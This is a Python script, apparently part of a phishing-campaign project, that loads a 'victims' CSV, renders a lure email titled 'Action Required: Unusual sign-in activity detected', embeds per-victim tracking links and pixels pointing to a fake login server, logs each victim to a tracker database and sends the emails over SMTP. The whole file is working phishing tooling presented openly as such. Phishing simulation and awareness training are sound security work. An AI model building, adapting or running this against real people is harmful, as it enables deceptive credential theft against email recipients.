"""
generator.py — Phishing email generator.

Usage
-----
    # Preview emails (print to stdout, no sending):
    python generator.py --victims victims_sample.csv

    # Send via SMTP:
    python generator.py --victims victims_sample.csv --send

Environment variables (required when --send is used)
-----------------------------------------------------
    SMTP_HOST        SMTP server hostname
    SMTP_PORT        SMTP server port (default 587)
    SMTP_USER        SMTP authentication username
    SMTP_PASS        SMTP authentication password
    FROM_EMAIL       Sender address shown in the From header
    PHISHING_DOMAIN  Base URL of the fake_login server
                     e.g. http://192.168.1.10:5001
"""

import argparse
import csv
import os
import smtplib
import sys
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText

from dotenv import load_dotenv
from jinja2 import Environment, FileSystemLoader

# ---------------------------------------------------------------------------
# Path bootstrap — add campaign/ to sys.path so tracker.db is importable
# ---------------------------------------------------------------------------
_SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
_CAMPAIGN_DIR = os.path.dirname(_SCRIPT_DIR)
if _CAMPAIGN_DIR not in sys.path:
    sys.path.insert(0, _CAMPAIGN_DIR)

from tracker.db import add_victim, init_db  # noqa: E402

# ---------------------------------------------------------------------------
# Load .env from the project root (two levels up from here)
# ---------------------------------------------------------------------------
_PROJECT_ROOT = os.path.dirname(_CAMPAIGN_DIR)
load_dotenv(os.path.join(_PROJECT_ROOT, ".env"))

# ---------------------------------------------------------------------------
# Jinja2 template environment
# ---------------------------------------------------------------------------
_TEMPLATE_DIR = os.path.join(_SCRIPT_DIR, "templates")
_jinja_env = Environment(
    loader=FileSystemLoader(_TEMPLATE_DIR),
    autoescape=False,   # HTML email — we control all variables
)


def _load_victims(csv_path: str) -> list[dict]:
    """Read a CSV with columns 'name' and 'email', return list of dicts."""
    victims = []
    with open(csv_path, newline="", encoding="utf-8") as fh:
        reader = csv.DictReader(fh)
        for row in reader:
            name = row.get("name", "").strip()
            email = row.get("email", "").strip()
            if name and email:
                victims.append({"name": name, "email": email})
    return victims


def _render_email(victim_name: str, tracking_url: str, pixel_url: str) -> str:
    """Render the Jinja2 email template and return the HTML string."""
    template = _jinja_env.get_template("email_template.html")
    return template.render(
        victim_name=victim_name,
        tracking_url=tracking_url,
        pixel_url=pixel_url,
    )


def _send_email(
    to_address: str,
    subject: str,
    html_body: str,
    smtp_host: str,
    smtp_port: int,
    smtp_user: str,
    smtp_pass: str,
    from_address: str,
) -> None:
    """Send a single HTML email via SMTP with STARTTLS."""
    msg = MIMEMultipart("alternative")
    msg["Subject"] = subject
    msg["From"] = from_address
    msg["To"] = to_address
    msg.attach(MIMEText(html_body, "html", "utf-8"))

    with smtplib.SMTP(smtp_host, smtp_port, timeout=30) as server:
        server.ehlo()
        server.starttls()
        server.login(smtp_user, smtp_pass)
        server.sendmail(from_address, [to_address], msg.as_string())


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Generate (and optionally send) phishing emails."
    )
    parser.add_argument(
        "--victims",
        required=True,
        metavar="CSV",
        help="Path to victim CSV file (columns: name, email)",
    )
    parser.add_argument(
        "--send",
        action="store_true",
        default=False,
        help="Actually send emails via SMTP (requires env vars)",
    )
    args = parser.parse_args()

    # ------------------------------------------------------------------
    # SMTP config from environment (only validated if --send is given)
    # ------------------------------------------------------------------
    phishing_domain = os.getenv("PHISHING_DOMAIN", "http://127.0.0.1:5001").rstrip("/")

    if args.send:
        smtp_host = os.environ["SMTP_HOST"]
        smtp_port = int(os.getenv("SMTP_PORT", "587"))
        smtp_user = os.environ["SMTP_USER"]
        smtp_pass = os.environ["SMTP_PASS"]
        from_email = os.environ["FROM_EMAIL"]
    else:
        smtp_host = smtp_port = smtp_user = smtp_pass = from_email = None

    # ------------------------------------------------------------------
    # Load victims and initialise DB
    # ------------------------------------------------------------------
    init_db()
    victims = _load_victims(args.victims)

    if not victims:
        print("[!] No valid victims found in CSV. Exiting.")
        sys.exit(1)

    print(f"[*] Loaded {len(victims)} victim(s) from '{args.victims}'")
    print(f"[*] Phishing domain: {phishing_domain}")
    print(f"[*] Send mode: {'ENABLED' if args.send else 'PREVIEW ONLY'}")
    print("-" * 70)

    subject = "Action Required: Unusual sign-in activity detected"

    for victim in victims:
        name = victim["name"]
        email = victim["email"]

        # Persist victim and obtain (or re-use) their unique token
        token = add_victim(email, name)

        tracking_url = f"{phishing_domain}/track/{token}"
        pixel_url    = f"{phishing_domain}/pixel/{token}.png"

        html_body = _render_email(
            victim_name=name,
            tracking_url=tracking_url,
            pixel_url=pixel_url,
        )

        if args.send:
            try:
                _send_email(
                    to_address=email,
                    subject=subject,
                    html_body=html_body,
                    smtp_host=smtp_host,
                    smtp_port=smtp_port,
                    smtp_user=smtp_user,
                    smtp_pass=smtp_pass,
                    from_address=from_email,
                )
                print(f"[+] Sent  → {email}  (token: {token})")
            except Exception as exc:
                print(f"[-] FAILED → {email}: {exc}")
        else:
            print(f"\n{'='*70}")
            print(f"TO:      {email}")
            print(f"NAME:    {name}")
            print(f"TOKEN:   {token}")
            print(f"TRACK:   {tracking_url}")
            print(f"PIXEL:   {pixel_url}")
            print(f"SUBJECT: {subject}")
            print(f"{'='*70}")
            print(html_body)

    print("\n[*] Done.")


if __name__ == "__main__":
    main()
